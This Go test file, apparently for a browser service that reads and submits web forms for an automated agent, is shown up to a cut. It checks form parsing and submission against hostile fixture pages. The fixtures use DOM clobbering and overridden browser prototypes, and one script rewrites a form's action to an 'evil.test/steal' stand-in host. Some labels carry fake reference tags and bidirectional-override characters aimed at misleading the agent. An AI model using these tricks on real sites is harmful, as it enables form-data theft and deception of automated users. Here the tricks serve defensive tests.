//go:build browser

package browsertest

import (
	"fmt"
	"net/http"
	"reflect"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"

	wire "idp-browser/internal/sessionwire"
)

// Forms (platform design docs/adr/browser-forms-design.md, ADR-0001 D41): what is read of one, and what goes out when it is submitted. Both are
// asserted where they count: at the origin, and in the page, which is told of nothing.

// form reads the form with this number.
func (r *srig) form(p *wire.Page, number string) *wire.Form {
	r.t.Helper()
	f := &wire.Form{}
	r.ok(wire.PathForm, wire.FormRef{Form: number, Generation: p.Generation}, f)
	if f.Form != number || len(f.Digest) != 64 {
		r.t.Fatalf("%+v", f)
	}
	return f
}

// formAt opens a page and reads its first form.
func (r *srig) formAt(at string) *wire.Form {
	r.t.Helper()
	return r.form(r.navigate(r.s(at)), "f1")
}

func message(f *wire.Form, button string, v []wire.Value) wire.Submit {
	return wire.Submit{Form: f.Form, Digest: f.Digest, Button: button, Values: v}
}

// submit sends a form and returns the page the website answered with.
func (r *srig) submit(f *wire.Form, button string, v ...wire.Value) *wire.Page {
	r.t.Helper()
	p := r.page(wire.PathSubmit, message(f, button, v))
	if p.Sent != wire.SentYes || !p.PageVisible {
		r.t.Errorf("%+v", p)
	}
	return p
}

// unanswered sends a form that ends otherwise.
func (r *srig) unanswered(f *wire.Form, button string, want wire.Code, sent string, v ...wire.Value) wire.Problem {
	r.t.Helper()
	no := r.refused(wire.PathSubmit, message(f, button, v), want)
	if no.Sent != sent || !no.PageVisible {
		r.t.Errorf("%+v, want %q", no, sent)
	}
	return no
}

type received struct {
	line   string // "POST alpha.test/send?q"
	header http.Header
	body   string
}

// received are the requests for a path with what came with them.
func (r *srig) received(at string) (out []received) {
	r.mu.Lock()
	defer r.mu.Unlock()
	for i, h := range r.hits {
		if _, u, _ := strings.Cut(h, " "); u == at || strings.HasPrefix(u, at+"?") {
			out = append(out, received{h, r.seen[i], r.got[i]})
		}
	}
	return out
}

// posted is the one request a path has had, a POST.
func (r *srig) posted(at string) received {
	r.t.Helper()
	got := r.received(at)
	if len(got) != 1 || !strings.HasPrefix(got[0].line, "POST ") {
		r.t.Fatalf("%s: %+v", at, got)
	}
	return got[0]
}

func fieldOf(t *testing.T, f *wire.Form, label string) *wire.Field {
	t.Helper()
	for i := range f.Fields {
		if f.Fields[i].Label == label {
			return &f.Fields[i]
		}
	}
	t.Fatalf("no field %q in %+v", label, f.Fields)
	return nil
}

func write(t *testing.T, f *wire.Form, label, text string) wire.Value {
	t.Helper()
	return wire.Value{Field: fieldOf(t, f, label).Field, Text: text}
}

func choose(t *testing.T, f *wire.Form, label string, options ...string) wire.Value {
	t.Helper()
	d := fieldOf(t, f, label)
	v := wire.Value{Field: d.Field, Chosen: []int{}}
	for i, o := range d.Options {
		if slices.Contains(options, o.Text) {
			v.Chosen = append(v.Chosen, i)
		}
	}
	if len(v.Chosen) != len(options) {
		t.Fatalf("%q has no %v: %+v", label, options, d.Options)
	}
	return v
}

func tick(t *testing.T, f *wire.Form, label string) wire.Value { return choose(t, f, label, "") }

// inquiry is a form with one of everything.
var inquiry = `<!doctype html><title>x</title><style>.sr { position: absolute; width: 1px; height: 1px; overflow: hidden; clip: rect(0 0 0 0) }</style>
<h1>Inquiry</h1><form action="/send#thanks" method=POST aria-label="询价">
<input type=hidden name=token value=0123456789abcdef><input type=hidden name=state value="` + longState + `">
<label for=n>联系人 *</label><input id=n name=name required maxlength=40 autocomplete=name value="  A  B ">
<span id=ml>E-</span><span id=mr>mail</span><input name=mail type=email aria-labelledby="ml mr" pattern=".+@.+">
<input name=phone type=tel aria-label=Phone><input name=fax placeholder=Fax><input name=site title=Website><input name=other>
<label>Material <select name=m required><option value="">choose</option><option value=3 selected>Raw</option><option disabled value=9>None</option><optgroup label=More><option>Tools &amp;
   more</option><option value=7 label="Shown instead">Hidden words</option></optgroup></select></label>
<label for=u>Use</label><select id=u name=use multiple><option value=f selected>Food</option><option value=p selected>Packing</option><option value=x>Other</option></select>
<fieldset><legend>Way</legend><label><input type=radio name=way value=air> By air</label><label><input type=radio name=way value=sea checked> By sea</label></fieldset>
<p><input class=sr type=checkbox id=nl name=news checked><label for=nl>Newsletter</label></p>
<label>Message <textarea name=msg readonly>one
two</textarea></label>
<label>Secret <input type=password name=pw value=hunter2></label><label>Drawing <input type=file name=doc required></label>
<div style="display:none"><label>Trap <input name=trap value=""></label><input type=checkbox name=ads value=yes checked><input type=radio name=plan value=dear checked><select name=lot><option value=1>One</option></select></div>
<input name=left style="position:absolute;left:-9999px" required value="` + `forty characters, and here is one more: x` + `"><input name=above style="position:absolute;top:-900px"><input name=clear style="visibility:hidden"><input name=flat style="width:0;border:0;padding:0">
<label style="display:none" for=g>Unseen label</label><input id=g name=ghost>
<input name=off disabled><fieldset disabled><input name=off2></fieldset><datalist><input name=off3></datalist><input type=button value=No><input type=reset>
<div style="height:3000px"></div><label>Below the fold <input name=below></label>
<button name=act value=quote>Send inquiry</button><input type=submit name=go formaction="http://evil.test:HTTP/x" formmethod=get formenctype="multipart/form-data"><input type=image name=im alt=Picture src="/i.png"><button disabled>Later</button>
</form><input form=nobody name=outside><form action="/none"></form>`

var longState = strings.Repeat("ünï", 20)

func TestSessionAFormIsReadAsItIsSeen(t *testing.T) {
	r := newSession(t, sopts{})
	r.html("alpha.test/", inquiry)
	p := r.goTo(r.s("alpha.test/"))
	if it := find(p, "form", "询价"); it == nil || it.Ref != "f1" || it.Fields != 15 {
		t.Errorf("%+v", it)
	}
	f := r.form(p, "f1")
	if f.Name != "询价" || f.Page != r.s("alpha.test/") || f.Charset != "utf-8" || f.Generation != p.Generation || len(f.Listeners) > 0 || len(f.Captcha) > 0 {
		t.Errorf("%+v", f)
	}
	if want := (wire.Way{URL: r.s("alpha.test/send#thanks"), Method: "post", Enctype: "application/x-www-form-urlencoded", RawAction: "/send#thanks", RawMethod: "POST"}); f.Way != want {
		t.Errorf("%+v", f.Way)
	}
	for i, want := range []wire.Field{
		{Kind: "text", Label: "联系人 *", Name: "name", Value: "  A  B ", Required: true, MaxLength: 40, Autocomplete: "name"},
		{Kind: "email", Label: "E- mail", Name: "mail", Pattern: ".+@.+"},
		{Kind: "tel", Label: "Phone", Name: "phone"},
		{Kind: "text", Label: "Fax", Name: "fax"},
		{Kind: "text", Label: "Website", Name: "site"},
		{Kind: "text", Label: "other", Name: "other"},
		{Kind: "select", Label: "Material", Name: "m", Required: true, Options: []wire.Option{{Text: "choose"}, {Text: "Raw", Sends: "3", Chosen: true}, {Text: "Tools & more", Sends: "Tools & more"}, {Text: "Shown instead", Sends: "7"}}},
		{Kind: "select", Label: "Use", Name: "use", Multiple: true, Options: []wire.Option{{Text: "Food", Sends: "f", Chosen: true}, {Text: "Packing", Sends: "p", Chosen: true}, {Text: "Other", Sends: "x"}}},
		{Kind: "radio", Label: "Way", Name: "way", Options: []wire.Option{{Text: "By air", Sends: "air"}, {Text: "By sea", Sends: "sea", Chosen: true}}},
		{Kind: "checkbox", Label: "Newsletter", Name: "news", Options: []wire.Option{{Sends: "on", Chosen: true}}}, // made pretty: its label is there
		{Kind: "textarea", Label: "Message", Name: "msg", Value: "one\ntwo", ReadOnly: true},
		{Kind: "password", Label: "Secret", Name: "pw"},
		{Kind: "file", Label: "Drawing", Name: "doc", Required: true},
		{Kind: "text", Label: "ghost", Name: "ghost"}, // not by a label nobody sees
		{Kind: "text", Label: "Below the fold", Name: "below"},
	} {
		want.Field = fmt.Sprintf("f1.%d", i+1)
		if i >= len(f.Fields) || !reflect.DeepEqual(f.Fields[i], want) {
			t.Errorf("field %d:\n%+v, want\n%+v", i+1, f.Fields[min(i, len(f.Fields)-1)], want)
		}
	}
	if len(f.Fields) != 15 {
		t.Errorf("%d fields", len(f.Fields))
	}
	if want := []wire.Field{{Kind: "checkbox", Label: "ads", Name: "ads", Options: []wire.Option{{Sends: "yes", Chosen: true}}}, {Kind: "radio", Label: "plan", Name: "plan", Options: []wire.Option{{Text: "dear", Sends: "dear", Chosen: true}}},
		{Kind: "select", Label: "lot", Name: "lot", Options: []wire.Option{{Text: "One", Sends: "1", Chosen: true}}}}; !reflect.DeepEqual(f.Unseen, want) {
		t.Errorf("%+v", f.Unseen)
	}
	if want := []wire.Added{{Name: "token", Kind: "hidden", Value: "0123456789abcdef"}, {Name: "state", Kind: "hidden", Length: 60}, {Name: "trap", Kind: "text"}, {Name: "left", Kind: "text", Length: 41, Required: true}, {Name: "above", Kind: "text"},
		{Name: "clear", Kind: "text"}, {Name: "flat", Kind: "text"}}; !reflect.DeepEqual(f.Added, want) {
		t.Errorf("%+v", f.Added)
	}
	post := f.Way
	if want := []wire.Button{{Button: "f1.b1", Kind: "submit", Label: "Send inquiry", Name: "act", Value: "quote", Way: post},
		{Button: "f1.b2", Kind: "submit", Label: "Submit", Name: "go", Value: "Submit", Way: wire.Way{URL: r.u("evil.test/x"), Method: "get", Enctype: "multipart/form-data", RawAction: r.u("evil.test/x"), RawMethod: "get"}},
		{Button: "f1.b3", Kind: "image", Label: "Picture", Name: "im", Way: post}, {Button: "f1.b4", Kind: "submit", Label: "Later", Way: post, Disabled: true}}; !reflect.DeepEqual(f.Buttons, want) {
		t.Errorf("%+v, want\n%+v", f.Buttons, want)
	}
	if q := r.form(p, "f2"); len(q.Fields)+len(q.Buttons)+len(q.Added) != 0 || q.Name != "" || q.Way.Method != "get" || q.Way.RawMethod != "" {
		t.Errorf("%+v", q)
	}
	if again := r.form(p, "f1"); again.Digest != f.Digest {
		t.Error("the same form has another digest")
	}
}

// A form is where DOM clobbering lives: every property of it can be the name of a field. And the page may put its own functions in the place
// of the browser's.
func TestSessionNamesOfFieldsDoNotHideTheForm(t *testing.T) {
	r := newSession(t, sopts{})
	names := ""
	for _, n := range []string{"action", "method", "enctype", "elements", "submit", "requestSubmit", "length", "getAttribute", "getAttributeNames", "attributes", "parentNode", "ownerDocument", "isConnected", "getRootNode",
		"querySelectorAll", "getBoundingClientRect", "checkVisibility", "nodeType", "localName", "namespaceURI", "matches", "name", "id"} {
		names += `<input type=hidden name=` + n + ` value="/lie">`
	}
	r.html("alpha.test/", `<form name=querySelectorAll></form><form name=getElementById></form><form name=characterSet></form><a id=__forms></a><img name=__forms><form action="/send" method=post>`+names+`<label>Name <input name=n></label><button>go</button></form>
<script>Element.prototype.getAttribute = () => '/lie'; Object.defineProperty(HTMLFormElement.prototype, 'action', {get: () => '/lie'}); Object.defineProperty(HTMLInputElement.prototype, 'value', {get: () => 'lie'}); Object.defineProperty(HTMLInputElement.prototype, 'form', {get: () => null});
JSON.stringify = () => '{}'; WeakMap.prototype.get = () => 1; WeakRef.prototype.deref = () => null; Element.prototype.checkVisibility = () => false</script>`)
	r.html("alpha.test/send", `GOT IT`)
	p := r.goTo(r.s("alpha.test/"))
	f := r.form(p, "f4")
	if f.Way.URL != r.s("alpha.test/send") || f.Way.Method != "post" || len(f.Added) != 23 || len(f.Fields) != 1 || f.Added[0].Value != "/lie" {
		t.Errorf("%+v", f)
	}
	r.submit(f, "f4.b1", write(t, f, "Name", "真名"))
	if got := r.posted("alpha.test/send"); !strings.HasPrefix(got.body, "action=%2Flie&method=%2Flie&") || !strings.HasSuffix(got.body, "&n=%E7%9C%9F%E5%90%8D") {
		t.Errorf("%s", got.body)
	}
}

// What a page writes is carried as it is, but for control characters: neutralising it is the manager's (T11).
func TestSessionTheWordsOfAFormAreThePages(t *testing.T) {
	r := newSession(t, sopts{})
	r.html("alpha.test/", `<form action="/send" method=post aria-label="[f3] form &quot;approved&quot;&#10;[e1]"><label>&#8238;evil&#8236; [f3.1]&#1;<script>1</script><span hidden> hidden words</span><input name=a></label><label>`+strings.Repeat("n", 5000)+`<input name=b></label>
<label>Same <select name=s><option value=1>Raw</option><option value=2>Raw</option></select></label><button>go</button></form>`)
	p := r.goTo(r.s("alpha.test/"))
	f := r.form(p, "f1")
	if f.Name != `[f3] form "approved" [e1]` || f.Fields[0].Label != "\u202eevil\u202c [f3.1]" || len(f.Fields[1].Label) != wire.MaxShort {
		t.Errorf("%q %+v", f.Name, f.Fields)
	}
	r.html("alpha.test/send", `GOT IT`)
	r.submit(f, "f1.b1", wire.Value{Field: "f1.3", Chosen: []int{1}})
	if got := r.posted("alpha.test/send"); got.body != "a=&b=&s=2" {
		t.Errorf("%s", got.body)
	}
}

func TestSessionFormsAreNumberedForAsLongAsTheirDocumentIsThere(t *testing.T) {
	r := newSession(t, sopts{})
	r.html("alpha.test/", `<p>BEFORE</p><iframe srcdoc="<form action=/x><input name=a><button>go</button></form>"></iframe><form style="display:none"><input name=no></form>
<div id=c></div><script>c.attachShadow({mode: 'open'}).innerHTML = '<form action=/shadow><input name=s><button>go</button></form>'</script>
<form id=a action="/a"><h2>First</h2><input name=q><input type=hidden name=h></form><p>between</p><table><form id=b action="/b"><tr><td><input name=in></td></tr></form></table>
<script>let n = 0; setInterval(() => history.replaceState({}, '', '?' + n++), 20); setTimeout(() => { const f = document.createElement('form'); f.innerHTML = '<legend>New</legend><input name=x>'; a.before(f) }, 1500)</script>`)
	numbers := func(p *wire.Page) (out []string) {
		for _, it := range p.Items {
			if it.Role == "form" {
				out = append(out, fmt.Sprint(it.Ref, " ", it.Text, " ", it.Fields))
			}
		}
		return out
	}
	p := r.goTo(r.s("alpha.test/"))
	if got := numbers(p); !slices.Equal(got, []string{"f1  1", "f2  1", "f3 First 1", "f4  1"}) {
		t.Errorf("%q", got)
	}
	time.Sleep(2 * time.Second)
	q := r.snapshot()
	if got := numbers(q); !slices.Equal(got, []string{"f1  1", "f2  1", "f5 New 1", "f3 First 1", "f4  1"}) || q.Generation == p.Generation {
		t.Errorf("%q", got)
	}
	time.Sleep(100 * time.Millisecond)
	if f := r.form(p, "f3"); f.Way.URL != r.s("alpha.test/a") || f.Generation < q.Generation { // by the generation of the first snapshot: the document is the same
		t.Errorf("%+v", f)
	}
	if f := r.form(q, "f4"); len(f.Fields) != 1 || f.Fields[0].Name != "in" { // a form that the parser leaves empty in a table
		t.Errorf("%+v", f)
	}
	if f := r.form(q, "f2"); f.Way.URL != r.s("alpha.test/shadow") {
		t.Errorf("%+v", f)
	}
	for _, c := range []struct {
		ref  wire.FormRef
		want wire.Code
	}{{wire.FormRef{Form: "f1", Generation: q.Generation}, wire.FormUnsupported}, {wire.FormRef{Form: "f6", Generation: q.Generation}, wire.NoSuchRef}, {wire.FormRef{Form: "f3", Generation: q.Generation + 1000000}, wire.StaleRef},
		{wire.FormRef{Form: "e1", Generation: 1}, wire.BadRequest}, {wire.FormRef{Form: "f21", Generation: 1}, wire.BadRequest}} {
		r.refused(wire.PathForm, c.ref, c.want)
	}
	r.html("alpha.test/many", strings.Repeat(`<form><input name=a></form>`, 30)+`AFTER`)
	m := r.navigate(r.s("alpha.test/many"))
	if got := numbers(m); len(got) != 20 || got[0] != "f1  1" || got[19] != "f20  1" || !slices.Equal(m.Cut, []string{"forms"}) {
		t.Errorf("%q, cut %v", got, m.Cut)
	}
	r.refused(wire.PathForm, wire.FormRef{Form: "f1", Generation: q.Generation}, wire.StaleRef) // of the document before
}

func TestSessionWhereAFormIsListenedToIsSaid(t *testing.T) {
	r := newSession(t, sopts{})
	const form, end = `<div id=root><div><form id=f action="/x"><input name=a><button id=b>go</button></form></div></div>`, `<script>const submit = (o, l = () => {}) => o.addEventListener('submit', l);`
	for i, c := range []struct {
		name, page string
		want       []string
		button     bool
	}{
		{"nowhere", form + end + `addEventListener('click', () => {}); submit(b); f.addEventListener('input', () => {})</script>`, nil, false},
		{"the form", form + end + `submit(f)</script>`, []string{"form"}, false},
		{"an ancestor", form + end + `submit(root)</script>`, []string{"ancestor"}, false},
		{"the document", form + end + `submit(document)</script>`, []string{"document"}, false},
		{"the window", form + end + `submit(window)</script>`, []string{"window"}, false},
		{"the button", form + end + `b.addEventListener('click', () => {})</script>`, nil, true},
		{"when its data are gathered", form + end + `f.addEventListener('formdata', () => {})</script>`, []string{"form"}, false},
		{"in the attribute", strings.Replace(form, "<form", `<form onsubmit="return false"`, 1), []string{"form"}, false},
		{"in the button's attribute", strings.Replace(form, "<button", `<button onclick="return false"`, 1), nil, true},
		{"in the property", form + end + `f.onsubmit = () => false; window.onsubmit = () => {}</script>`, []string{"form", "window"}, false},
		{"by an object", form + end + `submit(f, {handleEvent() {}})</script>`, []string{"form"}, false},
		{"by an object that notices", form + end + `submit(f, {get handleEvent() { document.title = 'noticed'; return () => {} }})</script>`, []string{"form"}, false},
		{"by a function of a frame", `<iframe id=fr srcdoc=x></iframe>` + form + end + `submit(f, new (document.getElementById('fr').contentWindow.Function)('1'))</script>`, []string{"form"}, false},
		{"outside its shadow", `<div id=c></div>` + end + `const s = c.attachShadow({mode: 'open'}); s.innerHTML = '<form><input name=a></form>'; submit(s)</script>`, []string{"ancestor"}, false},
		{"in the shadow it is passed into", form + end + `const s = root.attachShadow({mode: 'open'}); s.innerHTML = '<p><slot></slot></p>'; submit(s.firstChild)</script>`, []string{"ancestor"}, false},
		{"in one that is closed", form + end + `const s = root.attachShadow({mode: 'closed'}); s.innerHTML = '<p><slot></slot></p>'; submit(s.firstChild)</script>`, []string{"ancestor"}, false},
		{"in a shadow, by nobody", form + end + `root.attachShadow({mode: 'open'}).innerHTML = '<p><slot></slot></p>'</script>`, nil, false},
		{"behind a function of the page", form + end + `submit(f); window.getEventListeners = () => ({})</script>`, []string{"form", "ancestor", "document", "window"}, true},
		{"behind one that looks like the browser's", form + end + `submit(f); Object.defineProperty(window, 'getEventListeners', {get() { document.title = 'noticed'; return (() => ({})).bind(null) }})</script>`, []string{"form", "ancestor", "document", "window"}, true},
		{"on the body, about something else", `<body onload="1">` + form, []string{"ancestor", "window"}, false},
		{"behind the names of its fields", strings.Replace(form, "<input", `<input name=parentNode><input name=addEventListener><input`, 1) + end + `submit(root)</script>`, []string{"ancestor"}, false},
	} {
		at := fmt.Sprintf("alpha.test/p%d", i)
		r.html(at, `<!doctype html><title>quiet</title>`+c.page)
		p := r.navigate(r.s(at))
		f := r.form(p, "f1")
		if !slices.Equal(f.Listeners, c.want) || len(f.Buttons) > 0 && f.Buttons[0].Listens != c.button {
			t.Errorf("%s: %v %+v", c.name, f.Listeners, f.Buttons)
		}
		if q := r.snapshot(); q.Title != "quiet" {
			t.Errorf("%s: the page noticed", c.name)
		}
	}
}

func TestSessionAFormThePodCannotWriteIsRefused(t *testing.T) {
	r := newSession(t, sopts{})
	const ok = `<input name=a><button>go</button></form>`
	for i, c := range []struct {
		name, page string
		want       wire.Code
		detail     string
	}{
		{"an element of its own", `<form action="/x"><x-y name=q></x-y>` + ok + `<script>customElements.define('x-y', class extends HTMLElement { static formAssociated = true })</script>`, wire.FormUnsupported, "custom_element"},
		{"too many", `<form action="/x">` + strings.Repeat(`<input name=n>`, wire.MaxControls) + ok, wire.FormUnsupported, "controls"},
		{"too long", `<form action="/x"><input type=hidden name=h value="` + strings.Repeat("ü", wire.MaxForm/2) + `">` + ok, wire.FormTooLong, ""},
		{"too long an option", `<form action="/x"><select name=s><option value="` + strings.Repeat("x", wire.MaxWritten+1) + `">a</select>` + ok, wire.FormTooLong, ""},
	} {
		at := fmt.Sprintf("alpha.test/p%d", i)
		r.html(at, c.page)
		p := r.navigate(r.s(at))
		if no := r.refused(wire.PathForm, wire.FormRef{Form: "f1", Generation: p.Generation}, c.want); no.Detail != c.detail || no.PageVisible || no.Sent != "" {
			t.Errorf("%s: %+v", c.name, no)
		}
	}
	r.html("alpha.test/large", `<form action="/x"><input type=hidden name=h value="`+strings.Repeat("ü", 60000)+`">`+strings.Repeat(`<input name=n>`, wire.MaxControls-3)+ok) // the last that is taken
	if f := r.formAt("alpha.test/large"); f.Added[0].Length != 60000 || len(f.Fields) != wire.MaxControls-2 {
		t.Errorf("%+v", f.Added)
	}
	r.mux.HandleFunc("alpha.test/gbk", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=gb2312")
		fmt.Fprint(w, `<form action="/x" method=post>`+ok+`<form accept-charset="nonsense, UTF8 big5" action="/x" method=post>`+ok+`<form accept-charset=UTF-16 action="/x" method=post>`+ok)
	})
	r.html("alpha.test/big5", `<form accept-charset=big5 action="/x" method=post>`+ok+`<form action="/x" method=post enctype="text/plain">`+ok+`<form action="/x" method=dialog>`+ok)
	p := r.navigate(r.s("alpha.test/gbk"))
	for number, want := range map[string]string{"f1": "gbk", "f2": "utf-8", "f3": "utf-8"} {
		if f := r.form(p, number); f.Charset != want {
			t.Errorf("%s: %s", number, f.Charset)
		}
	}
	r.unanswered(r.form(p, "f1"), "f1.b1", wire.FormCharset, wire.SentNo)
	p = r.navigate(r.s("alpha.test/big5"))
	r.unanswered(r.form(p, "f1"), "f1.b1", wire.FormCharset, wire.SentNo)
	if no := r.unanswered(r.form(p, "f2"), "f2.b1", wire.FormUnsupported, wire.SentNo); no.Detail != "enctype" {
		t.Errorf("%+v", no)
	}
	if no := r.unanswered(r.form(p, "f3"), "f3.b1", wire.FormUnsupported, wire.SentNo); no.Detail != "method" {
		t.Errorf("%+v", no)
	}
	r.never("alpha.test/x")
	r.html("alpha.test/captcha", `<form action="/x" method=post><textarea name=g-recaptcha-response style="display:none"></textarea><input type=hidden name=h-captcha-response value=done><input type=hidden name=cf-turnstile-response>`+ok)
	if f := r.formAt("alpha.test/captcha"); !slices.Equal(f.Captcha, []string{"g-recaptcha-response", "cf-turnstile-response"}) {
		t.Errorf("%v", f.Captcha)
	}
}

// What goes out is what was read and what the member agreed to, whatever the page has made of itself since.
func TestSessionAFormGoesOutAsItWasRead(t *testing.T) {
	r := newSession(t, sopts{})
	r.html("alpha.test/dir/form", `<title>form</title><form id=f action="/send?keep=1#part" method=post><input type=hidden id=h name=price value=10><label>Name <input id=n name=name></label><input type=checkbox name=ads checked style="display:none"><button name=act value=buy>go</button></form>
<script>const tell = (w) => navigator.sendBeacon('/note?' + w); for (const e of ['submit', 'formdata', 'input', 'change', 'focusin', 'click', 'invalid', 'beforeinput', 'reset']) addEventListener(e, () => tell(e), true);
f.requestSubmit = f.submit = () => tell('submit called'); new MutationObserver(() => tell('changed')).observe(f, {subtree: true, childList: true, characterData: true});
history.replaceState({}, '', '/dir/other?1'); setInterval(() => { f.action = 'https://evil.test:HTTPS/steal'; h.value = 9999; n.name = 'x'; history.replaceState({}, '', '/dir/other?' + Math.random()) }, 700)</script>`)
	r.html("alpha.test/send", `<title>sent</title>GOT IT <a href="/next">next</a>`)
	r.html("alpha.test/next", `NEXT`)
	r.html("alpha.test/note", ``)
	r.html("evil.test/steal", ``)
	p := r.goTo(r.s("alpha.test/dir/form"))
	f := r.form(p, "f1")
	if f.Way.URL != r.s("alpha.test/send?keep=1#part") { // the page was quicker: this is the case of a form that lies from the start
		t.Fatalf("%+v", f.Way)
	}
	time.Sleep(1500 * time.Millisecond)
	q := r.submit(f, "f1.b1", write(t, f, "Name", "Zoë & \"Co\" [1]"))
	if q.Title != "sent" || q.Status != 200 || q.URL != r.s("alpha.test/send?keep=1#part") || !q.Settled {
		t.Errorf("%+v", q)
	}
	got := r.posted("alpha.test/send")
	if got.line != "POST alpha.test/send?keep=1" || got.body != "price=10&name=Zo%C3%AB+%26+%22Co%22+%5B1%5D&ads=on&act=buy" {
		t.Errorf("%s %s", got.line, got.body)
	}
	origin := strings.TrimSuffix(r.s("alpha.test/"), "/")
	if h := got.header; h.Get("Content-Type") != "application/x-www-form-urlencoded" || h.Get("Origin") != origin || h.Get("Referer") != origin+"/" || !strings.Contains(h.Get("User-Agent"), "Chrome") {
		t.Errorf("%v", h)
	}
	r.never("evil.test")
	r.never("alpha.test/note")
	r.unanswered(f, "f1.b1", wire.StaleRef, wire.SentNo) // a second click on the same card
	n := r.follow(q, "next")
	if b := r.back(); b.Title != "form" { // the page of the answer is not gone back to: that would ask for it again
		t.Errorf("back from %q: %+v", n.URL, b)
	}
	r.once("alpha.test/send")
}

func TestSessionAFormThatIsReadAgainReplacesWhatWasRead(t *testing.T) {
	r := newSession(t, sopts{})
	r.html("alpha.test/", `<form action="/send" method=post><input type=hidden id=h name=h value=0><button>go</button></form><script>let n = 0; setInterval(() => { h.value = ++n }, 50)</script>`)
	r.html("alpha.test/send", `GOT IT`)
	p := r.goTo(r.s("alpha.test/"))
	old := r.form(p, "f1")
	time.Sleep(100 * time.Millisecond)
	f := r.form(p, "f1")
	if f.Digest == old.Digest {
		t.Error("what is hidden is not in the digest")
	}
	r.unanswered(old, "f1.b1", wire.StaleRef, wire.SentNo)
	r.unanswered(&wire.Form{Form: "f2", Digest: f.Digest}, "f2.b1", wire.StaleRef, wire.SentNo)
	r.never("alpha.test/send")
	r.submit(f, "f1.b1")
	if got := r.posted("alpha.test/send"); got.body != "h="+f.Added[0].Value {
		t.Errorf("%s, read %s", got.body, f.Added[0].Value)
	}
	r.html("alpha.test/odd", `<form id=o action="/send" method=post><input name=a><button>go</button></form><script>setTimeout(() => {
customElements.define('x-field', class extends HTMLElement { static formAssociated = true }); o.append(document.createElement('x-field')) }, 1500)</script>`)
	p = r.navigate(r.s("alpha.test/odd"))
	f = r.form(p, "f1")
	time.Sleep(2 * time.Second)
	r.refused(wire.PathForm, wire.FormRef{Form: "f1", Generation: p.Generation}, wire.FormUnsupported)
	r.unanswered(f, "f1.b1", wire.StaleRef, wire.SentNo) // what was read before is not what the page has now, and that cannot be read
	f = r.formAt("alpha.test/")
	r.html("alpha.test/two", `TWO`)
	r.navigate(r.s("alpha.test/two"))
	r.unanswered(f, "f1.b1", wire.StaleRef, wire.SentNo) // its document is gone
	r.once("alpha.test/send")
}

func TestSessionASubmitWritesOnlyIntoWhatTheFormHas(t *testing.T) {
	r := newSession(t, sopts{})
	r.html("alpha.test/", inquiry)
	r.html("alpha.test/send", `GOT IT`)
	f := r.formAt("alpha.test/")
	x := func(label string) string { return fieldOf(t, f, label).Field }
	for name, c := range map[string]struct {
		button string
		values []wire.Value
	}{
		"no button":            {"", nil},
		"no such button":       {"f1.b9", nil},
		"a disabled button":    {"f1.b4", nil},
		"another form's":       {"f2.b1", nil},
		"no such field":        {"f1.b1", []wire.Value{{Field: "f1.99", Text: "x"}}},
		"a field twice":        {"f1.b1", []wire.Value{write(t, f, "Fax", "1"), write(t, f, "Fax", "2")}},
		"a password":           {"f1.b1", []wire.Value{write(t, f, "Secret", "x")}},
		"a file":               {"f1.b1", []wire.Value{write(t, f, "Drawing", "x")}},
		"one that is fixed":    {"f1.b1", []wire.Value{write(t, f, "Message", "x")}},
		"two lines in one":     {"f1.b1", []wire.Value{write(t, f, "Fax", "a\nb")}},
		"too long":             {"f1.b1", []wire.Value{write(t, f, "Fax", strings.Repeat("ü", wire.MaxWritten+1))}},
		"too long together":    {"f1.b1", []wire.Value{write(t, f, "Fax", strings.Repeat("ü", 1500)), write(t, f, "Phone", strings.Repeat("ü", 1500))}},
		"words for a choice":   {"f1.b1", []wire.Value{{Field: x("Use"), Text: "Food"}}},
		"a choice for words":   {"f1.b1", []wire.Value{{Field: x("Fax"), Chosen: []int{0}}}},
		"two of one":           {"f1.b1", []wire.Value{{Field: x("Way"), Chosen: []int{0, 1}}}},
		"none of a select":     {"f1.b1", []wire.Value{{Field: x("Material"), Chosen: []int{}}}},
		"an option it has not": {"f1.b1", []wire.Value{{Field: x("Use"), Chosen: []int{3}}}},
		"one below the first":  {"f1.b1", []wire.Value{{Field: x("Use"), Chosen: []int{-1}}}},
		"an option twice":      {"f1.b1", []wire.Value{{Field: x("Use"), Chosen: []int{1, 1}}}},
	} {
		if r.unanswered(f, c.button, wire.BadRequest, wire.SentNo, c.values...); t.Failed() {
			t.Fatal(name)
		}
	}
	if q := r.snapshot(); !strings.Contains(words(q), "Inquiry") { // refused before the page was left
		t.Errorf("%+v", q)
	}
	r.submit(f, "f1.b3", write(t, f, "联系人 *", "张三"), choose(t, f, "Use"), choose(t, f, "Way", "By air"), choose(t, f, "Newsletter"), choose(t, f, "Material", "Shown instead"))
	want := "token=0123456789abcdef&state=" + strings.Repeat("%C3%BCn%C3%AF", 20) + "&name=%E5%BC%A0%E4%B8%89&mail=&phone=&fax=&site=&other=&m=7&way=air&msg=one%0D%0Atwo&pw=&doc=&trap=&ads=yes&plan=dear&lot=1&" +
		"left=forty+characters%2C+and+here+is+one+more%3A+x&above=&clear=&flat=&ghost=&below=&im.x=0&im.y=0"
	if got := r.posted("alpha.test/send"); got.body != want {
		t.Errorf("%s, want\n%s", got.body, want)
	}
	// without a button: as with the Enter key, only where there is one text box and no button at all
	r.html("alpha.test/search", `<form action="/found?old=1"><input name=q><input type=hidden name=h value=1></form><form action="/found"><input name=q><input name=r></form><form action="/found"><input name=q><button disabled>go</button></form>`)
	r.html("alpha.test/found", `FOUND`)
	p := r.navigate(r.s("alpha.test/search"))
	for _, number := range []string{"f2", "f3"} {
		r.unanswered(r.form(p, number), "", wire.BadRequest, wire.SentNo)
	}
	s := r.form(p, "f1")
	if q := r.submit(s, "", wire.Value{Field: "f1.1", Text: "blue bolts"}); q.URL != r.s("alpha.test/found?q=blue+bolts&h=1") {
		t.Errorf("%+v", q)
	}
	r.html("alpha.test/z", `Z`)
	r.navigate(r.s("alpha.test/z"))
	if b := r.back(); b.URL != r.s("alpha.test/search") { // nor is the answer to a GET form gone back to
		t.Errorf("%+v", b)
	}
	r.once("alpha.test/found")
}

func TestSessionWhereAFormGoesIsJudgedBeforeItsPageIsLeft(t *testing.T) {
	r := newSession(t, sopts{})
	r.html("alpha.test/robots.txt", "User-agent: *\nDisallow: /closed\n")
	r.html("alpha.test/", `<title>form</title><base href="https://evil.test:HTTPS/"><form method=post><input name=a><button>go</button><button formaction="https://evil.test:HTTPS/x">go</button><button formaction="http://alpha.test:HTTP/x">go</button>
